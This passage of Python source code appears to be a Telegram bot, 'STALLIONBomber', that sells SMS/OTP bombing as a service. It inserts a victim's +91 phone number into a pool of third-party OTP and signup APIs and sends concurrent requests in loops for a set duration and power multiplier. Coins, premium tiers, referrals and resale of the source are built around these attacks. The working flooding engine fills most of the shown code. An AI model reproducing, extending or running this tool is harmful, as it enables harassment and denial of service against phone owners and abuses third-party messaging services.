                remote_updated = None
                try:
                    j = json.loads(content)
                    if isinstance(j, dict):
                        remote_updated = j.get("updated_at")
                except Exception:
                    pass

                local_updated = None
                if os.path.exists(API_DATA_FILE):
                    try:
                        with open(API_DATA_FILE, "r", encoding="utf-8") as f:
                            lj = json.load(f)
                            if isinstance(lj, dict):
                                local_updated = lj.get("updated_at")
                    except Exception:
                        pass

                should_write = False
                if not os.path.exists(API_DATA_FILE):
                    should_write = True
                elif remote_updated and local_updated:
                    try:
                        if datetime.fromisoformat(remote_updated) > datetime.fromisoformat(local_updated):
                            should_write = True
                    except Exception:
                        should_write = True
                elif remote_updated and not local_updated:
                    should_write = True

                if should_write:
                    with open(API_DATA_FILE, "wb") as f:
                        f.write(content)
                    logger.info(f"✅ Pulled API JSON from GitHub ({len(content)} bytes)")
                    return True
                logger.info("Local API JSON is up-to-date (remote not newer)")
                return False
    except Exception as e:
        logger.error(f"GitHub API file pull error: {e}")
        return False


# ==========================================
# 💣 BOMBER ENGINE
# ==========================================
class STALLIONBomber:
    def __init__(self):
        self.active_attacks = {}
        self.db = Database(DB_NAME)
        self.user_states = {}

    def is_admin(self, user_id) -> bool:
        return user_id == ADMIN_ID

    def is_premium(self, user_id) -> bool:
        return self.is_admin(user_id) or self.db.is_premium(user_id)

    def get_max_duration(self, user_id) -> int:
        return PREMIUM_DURATION if self.is_premium(user_id) else NORMAL_DURATION

    def load_apis(self):
        global ALL_APIS
        ALL_APIS = api_db.get_enabled()
        logger.info(f"ALL_APIS refreshed: {len(ALL_APIS)} enabled APIs")
        return ALL_APIS

    def _migrate_apis_if_needed(self) -> int:
        """One-time migration from old DB api_pool table to JSON."""
        if api_db.apis:
            return 0
        try:
            old_apis = self.db.get_all_apis_legacy()
            if not old_apis:
                return 0
            logger.info(f"Migrating {len(old_apis)} legacy APIs from DB → {API_DATA_FILE}...")
            migrated = 0
            for r in old_apis:
                headers = None
                body = None
                if r["headers"]:
                    try:
                        headers = json.loads(r["headers"])
                    except Exception:
                        headers = None
                if r["body"]:
                    try:
                        body = json.loads(r["body"])
                    except Exception:
                        body = None
                api_db.apis.append({
                    "id": int(r["id"]),
                    "name": r["name"] or f"API#{r['id']}",
                    "url": r["url"],
                    "method": (r["method"] or "GET").upper(),
                    "headers": headers,
                    "body": body,
                    "enabled": bool(r["enabled"]),
                    "last_status": r["last_status"],
                    "last_latency": r["last_latency"],
                    "created_at": r["created_at"],
                })
                migrated += 1
            api_db.save()
            logger.info(f"✅ Migrated {migrated} APIs to JSON file")
            return migrated
        except Exception as e:
            logger.error(f"API migration failed: {e}")
            return 0

    def get_user_power_options(self, user_id) -> list:
        if self.is_admin(user_id):
            return list(POWER_MODES.keys())
        if not self.is_premium(user_id):
            return ["100"]
        allowed = self.db.get_user_powers(user_id)
        return [p for p in allowed if p in POWER_MODES] or ["100"]

    def get_api_pool_for_user(self, user_id):
        pool = list(ALL_APIS)
        if not pool:
            return []
        if self.is_premium(user_id):
            return pool
        allowed_count = max(1, int(len(pool) * NORMAL_API_POWER_RATIO)) if len(pool) >= 2 else 1
        sampled = pool.copy()
        random.shuffle(sampled)
        return sampled[:allowed_count]

    def _prepare_request(self, api, phone, duration):
        url = api["url"]
        method = (api.get("method") or "GET").upper()
        headers = dict(api.get("headers") or {
            "User-Agent": ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                           "AppleWebKit/537.36 (KHTML, like Gecko) "
                           "Chrome/120.0.0.0 Safari/537.36")
        })
        data = None

        def replace(text, p):
            if isinstance(text, str):
                return text.replace("{no}", p).replace("{cc}", "91").replace("{mobile}", p)
            if isinstance(text, dict):
                return {k: replace(v, p) for k, v in text.items()}
            if isinstance(text, list):
                return [replace(i, p) for i in text]
            return text

        url = replace(url, phone)
        body = api.get("body")
        if body:
            data = replace(body, phone)
            if isinstance(data, dict):
                headers.setdefault("Content-Type", "application/json")
        return url, method, headers, data

    async def start_bombing(self, user_id, phone, duration, power="100",
                            username=None, first_name=None):
        if user_id in self.active_attacks:
            return "⚠️ An attack is already running. Use /stop first."

        if self.db.is_number_protected(phone) and not self.is_admin(user_id):
            self.db.log_activity(user_id, "PROTECTED_BLOCK", f"Blocked +91 {phone}")
            return f"🛡️ This number (+91 {phone}) is protected and cannot be targeted."

        is_prem = self.is_premium(user_id)
        is_owner = self.is_admin(user_id)

        if not is_prem:
            duration = min(duration, NORMAL_DURATION)
        else:
            if duration < 1 or duration > PREMIUM_DURATION:
                return f"⚠️ Duration must be between 1 and {PREMIUM_DURATION} minutes."

        allowed_powers = self.get_user_power_options(user_id)
        if power not in allowed_powers:
            power = "100"
        if POWER_MODES[power].get("owner_only") and not is_owner:
            power = "100"
        if POWER_MODES[power].get("vip_only") and not is_prem:
            power = "100"

        coin_cost = 0
        if not is_prem:
            coin_cost = duration * COIN_COST_PER_MINUTE
            have = self.db.get_coins(user_id)
            if have < coin_cost:
                return (
                    f"❌ <b>Insufficient coins!</b>\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"⏱ Duration: <b>{duration} min</b>\n"
                    f"💵 Cost: <b>{coin_cost} coins</b> ({COIN_COST_PER_MINUTE}/min)\n"
                    f"💰 You have: <b>{have} coins</b>\n"
                    f"📊 Need: <b>{coin_cost - have} more</b>\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"Earn via 🎁 Daily Gift or 🎟 Vouchers.\n"
                    f"Or upgrade to 💎 Premium for FREE attacks."
                )
            if not self.db.deduct_coins(user_id, coin_cost):
                return "❌ Failed to deduct coins. Try again."

        api_pool = self.get_api_pool_for_user(user_id)
        if not api_pool:
            if not is_prem and coin_cost > 0:
                self.db.add_coins(user_id, coin_cost, "coin_refund")
            return "❌ No APIs configured. Please contact admin " + ADMIN_CONTACT

        power_cfg = POWER_MODES[power]
        power_label = power_cfg["label"]

        attack_id = f"atk_{int(time.time())}"
        now = time.time()
        self.active_attacks[user_id] = {
            "phone": phone,
            "running": True,
            "start_time": now,
            "expires_at": now + duration * 60,
            "duration": duration,
            "success": 0,
            "failed": 0,
            "id": attack_id,
            "api_count": len(api_pool),
            "power": power,
            "power_mult": power_cfg["mult"],
            "user_id": user_id,
            "username": username or "",
            "first_name": first_name or "",
        }

        self.db.record_attack_start(user_id, phone, duration, power_label)
        asyncio.create_task(
            self._bomb_worker(user_id, phone, duration, api_pool,
                              power_cfg["mult"], power_cfg["no_sleep"])
        )

        cost_line = (
            f"💰 <b>Cost:</b> {coin_cost} coins (Balance: {self.db.get_coins(user_id)})\n"
            if not is_prem else "💰 <b>Cost:</b> FREE (Premium)\n"
        )
        return (
            "🚀 <b>ATTACK LAUNCHED</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            f"🎯 <b>Target:</b> +91 <code>{phone}</code>\n"
            f"⏱ <b>Duration:</b> {duration} min(s)\n"
            f"⚡ <b>Power:</b> {power_label}\n"
            f"🔌 <b>APIs:</b> {len(api_pool)} / {len(ALL_APIS)}\n"
            f"{cost_line}"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "Use /stop at any time to cancel."
        )

    async def stop_bombing(self, user_id):
        if user_id in self.active_attacks:
            self.active_attacks[user_id]["running"] = False
            stats = self.active_attacks.pop(user_id)
            elapsed = int(time.time() - stats["start_time"])
            self.db.log_activity(
                user_id, "ATTACK_STOPPED",
                f"+91 {stats['phone']} | ok={stats['success']} fail={stats['failed']} elapsed={elapsed}s",
            )
            return (
                "🛑 <b>ATTACK STOPPED</b>\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                f"🎯 <b>Target:</b> +91 <code>{stats['phone']}</code>\n"
                f"✅ <b>Sent:</b> {stats['success']}  |  ❌ <b>Failed:</b> {stats['failed']}\n"
                f"⏳ <b>Elapsed:</b> {elapsed}s"
            )
        return "ℹ️ You do not have an active attack running."

    async def _bomb_worker(self, user_id, phone, duration, api_pool,
                           power_mult=1, no_sleep=False):
        end_time = time.time() + (duration * 60)
        semaphore = asyncio.Semaphore(MAX_CONCURRENT_REQUESTS)

        try:
            async with aiohttp.ClientSession() as session:
                while (
                    user_id in self.active_attacks
                    and self.active_attacks[user_id]["running"]
                    and time.time() < end_time
                ):
                    if not api_pool:
                        await asyncio.sleep(2)
                        continue

                    tasks = []
                    for api in api_pool:
                        if not self.active_attacks.get(user_id, {}).get("running"):
                            break
                        for _ in range(max(1, int(power_mult))):
                            try:
                                url, method, headers, data = self._prepare_request(api, phone, duration)
                                tasks.append(
                                    self._send_safe_request(
                                        semaphore, session, url, method, headers, data, user_id
                                    )
                                )
                            except Exception as e:
                                logger.debug("Skipping API %s: %s", api.get("name", "?"), e)

                    if tasks:
                        try:
                            await asyncio.gather(*tasks, return_exceptions=True)
                        except Exception:
                            pass

                    await asyncio.sleep(0)
                    if no_sleep:
                        await asyncio.sleep(CYCLE_SLEEP_MAX)
                    else:
                        await asyncio.sleep(CYCLE_SLEEP_NORMAL)
        finally:
            if user_id in self.active_attacks:
                finished = self.active_attacks.pop(user_id)
                self.db.log_activity(
                    user_id, "ATTACK_COMPLETED",
                    f"+91 {phone} | ok={finished['success']} fail={finished['failed']}",
                )

    async def _send_safe_request(self, semaphore, session, url, method, headers, data, user_id):
        if user_id not in self.active_attacks:
            return
        async with semaphore:
            success = False
            try:
                timeout = aiohttp.ClientTimeout(total=API_TIMEOUT)
                if method == "POST":
                    if isinstance(data, dict):
                        async with session.post(url, headers=headers, json=data, timeout=timeout) as resp:
                            success = resp.status in (200, 201, 202, 204)
                    else:
                        async with session.post(url, headers=headers, data=data, timeout=timeout) as resp:
                            success = resp.status in (200, 201, 202, 204)
                else:
                    async with session.get(url, headers=headers, timeout=timeout) as resp:
                        success = resp.status in (200, 201, 202, 204)
            except Exception:
                success = False

            if user_id in self.active_attacks:
                if success:
                    self.active_attacks[user_id]["success"] += 1
                else:
                    self.active_attacks[user_id]["failed"] += 1

    async def ping_apis(self, only_ids=None):
        apis = api_db.get_all()
        if only_ids:
            apis = [a for a in apis if int(a.get("id", -1)) in only_ids]
        if not apis:
            return []

        async def ping_one(api):
            url = api.get("url", "")
            try:
                parsed = urlparse(url)
                host = parsed.hostname
                port = parsed.port or (443 if parsed.scheme == "https" else 80)
                if not host:
                    return {"id": api.get("id"), "name": api.get("name", "API"),
                            "ok": False, "error": "bad url"}
                t0 = time.time()
                reader, writer = await asyncio.wait_for(asyncio.open_connection(host, port), timeout=3)
                latency = int((time.time() - t0) * 1000)
                writer.close()
                try:
                    await writer.wait_closed()
                except Exception:
                    pass
                return {"id": api.get("id"), "name": api.get("name", "API"),
                        "ok": True, "latency": latency, "host": host}
            except Exception as e:
                return {"id": api.get("id"), "name": api.get("name", "API"),
                        "ok": False, "error": str(e)[:60]}

        results = await asyncio.gather(*[ping_one(a) for a in apis], return_exceptions=True)

        for r in results:
            if isinstance(r, dict) and r.get("ok"):
                api_db.update_status(r["id"], status="reachable", latency=r.get("latency"), save=False)
            elif isinstance(r, dict):
                api_db.update_status(r["id"], status="unreachable", save=False)
        api_db.save()
        return [r for r in results if isinstance(r, dict)]

    async def check_apis_working(self):
        apis = api_db.get_all()
        if not apis:
            return []
        results = []
        async with aiohttp.ClientSession() as session:
            for api in apis:
                t0 = time.time()
                try:
                    url, method, headers, data = self._prepare_request(api, "9999999999", 1)
                    timeout = aiohttp.ClientTimeout(total=6)
                    if method == "POST":
                        if isinstance(data, dict):
                            async with session.post(url, headers=headers, json=data, timeout=timeout) as resp:
                                status = resp.status
                        else:
                            async with session.post(url, headers=headers, data=data, timeout=timeout) as resp:
                                status = resp.status
                    else:
                        async with session.get(url, headers=headers, timeout=timeout) as resp:
                            status = resp.status
                    latency = int((time.time() - t0) * 1000)
                    ok = status in (200, 201, 202, 204)
                    api_db.update_status(api.get("id"), enabled=ok, status=str(status),
                                         latency=latency, save=False)
                    results.append({"id": api.get("id"), "name": api.get("name", "API"),
                                    "ok": ok, "status": status, "latency": latency})
                except Exception as e:
                    api_db.update_status(api.get("id"), enabled=False, status="error", save=False)
                    results.append({"id": api.get("id"), "name": api.get("name", "API"),
                                    "ok": False, "error": str(e)[:60]})
        api_db.save()
        self.load_apis()
        return results


# ==========================================
# 🛡️ BOOTSTRAP HOSTING
# ==========================================
hosting.start_web_server()
hosting.configure(DB_NAME)
hosting.restore_on_boot()
hosting.start_background_workers()

api_db = APIDatabase(API_DATA_FILE)   # JSON file for APIs
bomber = STALLIONBomber()             # Main DB
# NOTE: bomber.load_apis() is deferred to main() after the GitHub pull of apis_data.json.


# ==========================================
# 🎨 UI HELPERS
# ==========================================
def configured_prices() -> dict:
    return {
        "10": bomber.db.get_setting("price_10", PREMIUM_PACKAGES["10"]["price"]),
        "30": bomber.db.get_setting("price_30", PREMIUM_PACKAGES["30"]["price"]),
        "365": bomber.db.get_setting("price_365", PREMIUM_PACKAGES["365"]["price"]),
        "bot_src": bomber.db.get_setting("price_bot_src", "₹999"),
    }


def maintenance_on() -> bool:
    return bomber.db.get_setting("maintenance_mode", "off") == "on"


def main_reply_keyboard(user_id: int) -> ReplyKeyboardMarkup:
    rows = [
        [KeyboardButton("🚀 Launch Attack"), KeyboardButton("🛑 Stop Attack")],
        [KeyboardButton("💎 Premium Plans"), KeyboardButton("💼 Wallet & Coins")],
        [KeyboardButton("👤 Account & Referrals"), KeyboardButton("🏓 Ping")],
    ]
    if bomber.is_admin(user_id):
        rows.append([KeyboardButton("🛠 Admin Panel")])
    return ReplyKeyboardMarkup(rows, resize_keyboard=True)


def main_inline_keyboard(user_id: int) -> InlineKeyboardMarkup:
    rows = [
        [
            InlineKeyboardButton("🚀 Launch Attack", callback_data="menu_attack"),
            InlineKeyboardButton("💎 Premium Plans", callback_data="menu_premium"),
        ],
        [
            InlineKeyboardButton("💼 Wallet & Coins", callback_data="menu_wallet"),
            InlineKeyboardButton("👤 My Account", callback_data="menu_account"),
        ],
        [
            InlineKeyboardButton("🎁 Referral Link", callback_data="menu_referral"),
            InlineKeyboardButton("🛒 Buy Bot Source", callback_data="menu_buy_src"),
        ],
    ]
    if bomber.is_admin(user_id):
        rows.append([InlineKeyboardButton("🛠 Admin Panel", callback_data="admin_panel")])
    return InlineKeyboardMarkup(rows)


async def check_force_join(bot, user_id):
    if bomber.is_admin(user_id):
        return True, []
    channels = bomber.db.get_force_channels()
    if not channels:
        return True, []
    missing = []
    for ch in channels:
        chat_id_raw = ch["chat_id"]
        try:
            lookup_id = int(chat_id_raw) if chat_id_raw.lstrip("-").isdigit() else chat_id_raw
            member = await bot.get_chat_member(chat_id=lookup_id, user_id=user_id)
            if member.status in ("left", "kicked"):
                missing.append(ch)
        except Exception as e:
            logger.warning("Force-join check failed for %s: %s", chat_id_raw, e)
            missing.append(ch)
    return len(missing) == 0, missing


def build_force_join_markup(missing_channels) -> InlineKeyboardMarkup:
    buttons = []
    for idx, ch in enumerate(missing_channels, start=1):
        title = ch["title"] or f"Channel {idx}"
        link = ch["invite_link"]
        if not link and str(ch["chat_id"]).startswith("@"):
            link = f"https://t.me/{str(ch['chat_id']).lstrip('@')}"
        if link:
            buttons.append([InlineKeyboardButton(f"📢 Join {title}", url=link)])
    buttons.append([InlineKeyboardButton("✅ Joined — Verify", callback_data="verify_join")])
    return InlineKeyboardMarkup(buttons)


async def ensure_user_allowed(update, context):
    user = update.effective_user
    if not user:
        return False
    uid = user.id

    if maintenance_on() and not bomber.is_admin(uid):
        msg = bomber.db.get_setting(
            "maintenance_msg",
            "🔧 <b>Bot is under maintenance.</b>\nPlease try again later.\n"
            f"Contact {ADMIN_CONTACT}",
        )
        if update.callback_query:
            await update.callback_query.message.reply_text(msg, parse_mode="HTML")
        elif update.message:
            await update.message.reply_text(msg, parse_mode="HTML")
        return False

    if bomber.db.is_banned(uid) and not bomber.is_admin(uid):
        text = f"🚫 Your account has been banned from using this bot.\nContact {ADMIN_CONTACT}"
        if update.callback_query:
            await update.callback_query.message.reply_text(text)
        elif update.message:
            await update.message.reply_text(text)
        return False

    joined, missing = await check_force_join(context.bot, uid)
    if not joined:
        text = "🔒 Please join our required channel(s) below to continue:"
        markup = build_force_join_markup(missing)
        if update.callback_query:
            await update.callback_query.message.reply_text(text, reply_markup=markup)
        elif update.message:
            await update.message.reply_text(text, reply_markup=markup)
        return False
    return True


def format_account_text(user) -> str:
    uid = user.id
    is_prem = bomber.is_premium(uid)
    expiry = bomber.db.get_premium_expiry(uid)
    row = bomber.db.get_user(uid)
    coins = bomber.db.get_coins(uid)
    ref_count = row["referral_count"] if row else 0
    total_attacks = row["total_attacks"] if row else 0

    if bomber.is_admin(uid):
        tier_label = "👑 Admin (Unlimited)"
        attack_label = "Unlimited timer | FREE"
        power_label = "All power modes"
    elif is_prem and expiry:
        powers = bomber.db.get_user_powers(uid)
        tier_label = f"💎 Premium (Expires {expiry.strftime('%Y-%m-%d %H:%M')})"
        attack_label = f"Custom timer up to {PREMIUM_DURATION} min | FREE"
        power_label = ", ".join(f"{p}%" for p in powers) or "100%"
    else:
        tier_label = "🆓 Free / Normal"
        attack_label = f"{NORMAL_DURATION} min max | {COIN_COST_PER_MINUTE} coins/min"
        power_label = "50% Standard API Pool"

    return (
        "👤 <b>ACCOUNT OVERVIEW</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"🆔 <b>User ID:</b> <code>{uid}</code>\n"
        f"🏷 <b>Plan:</b> {tier_label}\n"
        f"💰 <b>Coins:</b> {coins}\n"
        f"⚡ <b>API Power:</b> {power_label}\n"
        f"📊 <b>Attack Mode:</b> {attack_label}\n"
        f"🎯 <b>Total Attacks:</b> {total_attacks}\n"
        f"🎁 <b>Completed Referrals:</b> {ref_count}\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"📩 Support: {ADMIN_CONTACT}"
    )


def format_premium_plans_text() -> str:
    prices = configured_prices()
    lines = ["💎 <b>PREMIUM PLANS & PERKS</b>", "━━━━━━━━━━━━━━━━━━━━"]
    for key, pkg in PREMIUM_PACKAGES.items():
        lines.append(f"• <b>{pkg['name']}</b> — <b>{prices[key]}</b> ({pkg['days']} days)")
    lines.extend([
        "━━━━━━━━━━━━━━━━━━━━",
        "✨ <b>What You Unlock:</b>",
        f"• Custom attack timer up to {PREMIUM_DURATION} min",
        "• 100% full API power (vs 50% on Free)",
        "• 🆓 FREE attacks (no coin cost)",
        "• ⚡ 200% / ⚡⚡ 300% power (when admin enables)",
        "",
        f"💡 Invite 1 friend via your referral link to earn {REFERRAL_REWARD_HOURS}h Premium free!",
        f"📩 Contact {ADMIN_CONTACT} to activate a plan.",
    ])
    return "\n".join(lines)


# ==========================================
# 🎮 USER HANDLERS
# ==========================================
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    if not user:
        return

    referrer_id = None
    if context.args:
        arg = context.args[0].strip()
        if arg.startswith("ref_") and arg[4:].isdigit():
            referrer_id = int(arg[4:])

    reward = bomber.db.add_user(user.id, user.username, user.first_name, referrer_id=referrer_id)
    if reward:
        try:
            await context.bot.send_message(
                chat_id=reward["referrer_id"],
                text=(
                    f"🎉 <b>Referral Reward Unlocked!</b>\n"
                    f"Someone joined using your invite link.\n"
                    f"You received <b>+{REFERRAL_REWARD_HOURS} hour</b> of Premium access "
                    f"(expires {reward['new_expiry'].strftime('%Y-%m-%d %H:%M')})."
                ),
                parse_mode="HTML",
            )
        except Exception:
            pass

    if not await ensure_user_allowed(update, context):
        return

    bomber.user_states.pop(user.id, None)
    coins = bomber.db.get_coins(user.id)
    welcome_text = (
        f"👋 Welcome, <b>{user.first_name or 'User'}</b>!\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "⚡ Fast, clean, and structured control panel.\n"
        f"🔌 Loaded APIs: <b>{len(ALL_APIS)}</b>\n"
        f"💰 Your Coins: <b>{coins}</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "Choose an action below:"
    )
    if update.callback_query:
        await update.callback_query.edit_message_text(
            welcome_text, reply_markup=main_inline_keyboard(user.id), parse_mode="HTML")
    else:
        await update.message.reply_text(
            welcome_text, reply_markup=main_reply_keyboard(user.id), parse_mode="HTML")
        await update.message.reply_text(
            "Quick Menu:", reply_markup=main_inline_keyboard(user.id))


async def show_attack_menu(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not await ensure_user_allowed(update, context):
        return
    is_prem = bomber.is_premium(user_id)
    if is_prem:
        rows = [
            [
                InlineKeyboardButton("5 Min", callback_data="dur_5"),
                InlineKeyboardButton("15 Min", callback_data="dur_15"),
                InlineKeyboardButton("30 Min", callback_data="dur_30"),
            ],
            [
                InlineKeyboardButton("60 Min", callback_data="dur_60"),
                InlineKeyboardButton(f"✏️ Custom (1–{PREMIUM_DURATION})", callback_data="dur_custom"),
            ],
            [InlineKeyboardButton("⬅️ Back", callback_data="menu_home")],
        ]
        text = (
            "🚀 <b>LAUNCH ATTACK (PREMIUM MODE)</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            f"Max duration: <b>{PREMIUM_DURATION} minutes</b>\n"
            "Pick a preset or enter a custom timer.\n"
        )
    else:
        coins = bomber.db.get_coins(user_id)
        cost = NORMAL_DURATION * COIN_COST_PER_MINUTE
        rows = [
            [InlineKeyboardButton(f"⏱ {NORMAL_DURATION} Min ({cost} coins)",
                                  callback_data=f"dur_{NORMAL_DURATION}")],
            [InlineKeyboardButton("💼 Earn Coins", callback_data="menu_wallet")],
            [InlineKeyboardButton("💎 Upgrade for Custom Timer", callback_data="menu_premium")],
            [InlineKeyboardButton("⬅️ Back", callback_data="menu_home")],
        ]
        text = (
            "🚀 <b>LAUNCH ATTACK (FREE MODE)</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            f"⏱ Max Duration: <b>{NORMAL_DURATION} minutes</b>\n"
            f"💵 Attack Cost: <b>{cost} coins</b> ({COIN_COST_PER_MINUTE}/min)\n"
            f"💰 Your Balance: <b>{coins} coins</b>\n"
            "⚡ API Power: <b>50%</b>\n"
            "━━━━━━━━━━━━━━━━━━━━"
        )

    markup = InlineKeyboardMarkup(rows)
    if update.callback_query:
        await update.callback_query.edit_message_text(text, reply_markup=markup, parse_mode="HTML")
    else:
        await update.message.reply_text(text, reply_markup=markup, parse_mode="HTML")


async def show_power_menu(update: Update, context: ContextTypes.DEFAULT_TYPE, duration: int):
    user_id = update.effective_user.id
    options = bomber.get_user_power_options(user_id)
    rows = []
    for key in options:
        if key in POWER_MODES:
            cfg = POWER_MODES[key]
            rows.append([InlineKeyboardButton(cfg["label"], callback_data=f"power_{key}")])
    rows.append([InlineKeyboardButton("⬅️ Back", callback_data="menu_attack")])

    text = (
        "⚡ <b>SELECT POWER MODE</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"⏱ <b>Duration:</b> {duration} minutes\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "Choose from your available power modes below."
    )
    markup = InlineKeyboardMarkup(rows)
    if update.callback_query:
        await update.callback_query.edit_message_text(text, reply_markup=markup, parse_mode="HTML")
    else:
        await update.message.reply_text(text, reply_markup=markup, parse_mode="HTML")


async def show_premium_menu(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await ensure_user_allowed(update, context):
        return
    prices = configured_prices()
    rows = [
        [
            InlineKeyboardButton(
                f"{PREMIUM_PACKAGES['10']['name']} ({prices['10']})", callback_data="pkg_10"),
            InlineKeyboardButton(
                f"{PREMIUM_PACKAGES['30']['name']} ({prices['30']})", callback_data="pkg_30"),
        ],
        [
            InlineKeyboardButton(
                f"{PREMIUM_PACKAGES['365']['name']} ({prices['365']})", callback_data="pkg_365"),
        ],
        [InlineKeyboardButton(f"🛒 Buy Bot Source ({prices['bot_src']})", callback_data="menu_buy_src")],
        [InlineKeyboardButton("🎁 Earn Free Premium via Referral", callback_data="menu_referral")],
        [InlineKeyboardButton("⬅️ Back", callback_data="menu_home")],
    ]
    text = format_premium_plans_text()
    markup = InlineKeyboardMarkup(rows)
    if update.callback_query:
        await update.callback_query.edit_message_text(text, reply_markup=markup, parse_mode="HTML")
    else:
        await update.message.reply_text(text, reply_markup=markup, parse_mode="HTML")


async def show_buy_src(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await ensure_user_allowed(update, context):
        return
    prices = configured_prices()
    text = (
        "🛒 <b>BUY THIS BOT SOURCE</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"💵 <b>Price:</b> {prices['bot_src']}\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "✅ Full Python source code\n"
        "✅ Unlimited API slots\n"
        "✅ Admin panel included\n"
        "✅ Free future minor updates\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"📩 Contact {ADMIN_CONTACT} to purchase."
    )
    markup = InlineKeyboardMarkup([
        [InlineKeyboardButton("⬅️ Back", callback_data="menu_premium")]
    ])
    if update.callback_query:
        await update.callback_query.edit_message_text(text, reply_markup=markup, parse_mode="HTML")
    else:
        await update.message.reply_text(text, reply_markup=markup, parse_mode="HTML")


async def show_referral_info(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    if not await ensure_user_allowed(update, context):
        return
    bot_username = context.bot.username or "YourBot"
    ref_link = f"https://t.me/{bot_username}?start=ref_{user.id}"
    row = bomber.db.get_user(user.id)
    ref_count = row["referral_count"] if row else 0
    text = (
        "🎁 <b>REFERRAL PROGRAM</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"• Reward: <b>+{REFERRAL_REWARD_HOURS} Hour Premium</b> per 1 referral\n"
        f"• Your Referrals: <b>{ref_count}</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"🔗 <b>Your Invite Link:</b>\n<code>{ref_link}</code>"
    )
    markup = InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Back", callback_data="menu_home")]])
    if update.callback_query:
        await update.callback_query.edit_message_text(text, reply_markup=markup, parse_mode="HTML")
    else:
        await update.message.reply_text(text, reply_markup=markup, parse_mode="HTML")


async def show_account_info(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    if not await ensure_user_allowed(update, context):
        return
    text = format_account_text(user)
    markup = InlineKeyboardMarkup([
        [InlineKeyboardButton("💼 Wallet", callback_data="menu_wallet"),
         InlineKeyboardButton("💎 Plans", callback_data="menu_premium")],
        [InlineKeyboardButton("🎁 Referrals", callback_data="menu_referral")],
        [InlineKeyboardButton("⬅️ Back", callback_data="menu_home")],
    ])
    if update.callback_query:
        await update.callback_query.edit_message_text(text, reply_markup=markup, parse_mode="HTML")
    else:
        await update.message.reply_text(text, reply_markup=markup, parse_mode="HTML")


async def show_wallet_menu(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    if not await ensure_user_allowed(update, context):
        return
    user_id = user.id
    coins = bomber.db.get_coins(user_id)
    can_gift = bomber.db.can_claim_daily_gift(user_id)
    gift_status = "✅ Available" if can_gift else "⏳ Claimed today"
    is_prem = bomber.is_premium(user_id)
    cost_line = ("• 💎 Premium: attacks are <b>FREE</b>\n" if is_prem
                 else f"• 🆓 Normal: <b>{COIN_COST_PER_MINUTE} coins/minute</b>\n")
    text = (
        "💼 <b>WALLET & COINS</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"💰 <b>Balance:</b> {coins} coins\n"
        f"🎁 <b>Daily Gift:</b> {gift_status} (+{DAILY_GIFT_COINS} coins)\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"{cost_line}"
        "• 🎟 Redeem vouchers from admin to earn coins\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"📩 Support: {ADMIN_CONTACT}"
    )
    rows = [
        [InlineKeyboardButton(f"🎁 Claim Daily Gift (+{DAILY_GIFT_COINS})", callback_data="wallet_daily_gift")],
        [InlineKeyboardButton("🎟 Redeem Voucher", callback_data="wallet_redeem_voucher")],
        [InlineKeyboardButton("⬅️ Back", callback_data="menu_home")],
    ]
    markup = InlineKeyboardMarkup(rows)
    if update.callback_query:
        await update.callback_query.edit_message_text(text, reply_markup=markup, parse_mode="HTML")
    else:
        await update.message.reply_text(text, reply_markup=markup, parse_mode="HTML")


async def stop_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await ensure_user_allowed(update, context):
        return
    msg = await bomber.stop_bombing(update.effective_user.id)
    await update.message.reply_text(msg, parse_mode="HTML")


async def redeem_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await ensure_user_allowed(update, context):
        return
    if not context.args:
        await update.message.reply_text(
            "Usage: <code>/redeem &lt;voucher_code&gt;</code>", parse_mode="HTML")
        return
    code = context.args[0].strip().upper()
    result = bomber.db.redeem_voucher(code, update.effective_user.id)
    if "error" in result:
        msgs = {"not_found": "❌ Voucher not found.", "expired": "❌ Voucher expired.",
                "used_up": "❌ Voucher used up.", "already_redeemed": "❌ Already redeemed."}
        await update.message.reply_text(msgs.get(result["error"], "❌ Invalid voucher."))
        return
    new_bal = bomber.db.get_coins(update.effective_user.id)
    await update.message.reply_text(
        f"✅ <b>Voucher Redeemed!</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"🎟 Code: <code>{code}</code>\n"
        f"🪙 Added: <b>+{result['coins']} coins</b>\n"
        f"💰 New Balance: <b>{new_bal} coins</b>",
        parse_mode="HTML",
    )


async def wallet_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await show_wallet_menu(update, context)


async def ping_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await ensure_user_allowed(update, context):
        return
    msg = await update.message.reply_text("🏓 Pinging APIs (TCP)…")
    t0 = time.time()
    results = await bomber.ping_apis()
    elapsed = int((time.time() - t0) * 1000)
    if not results:
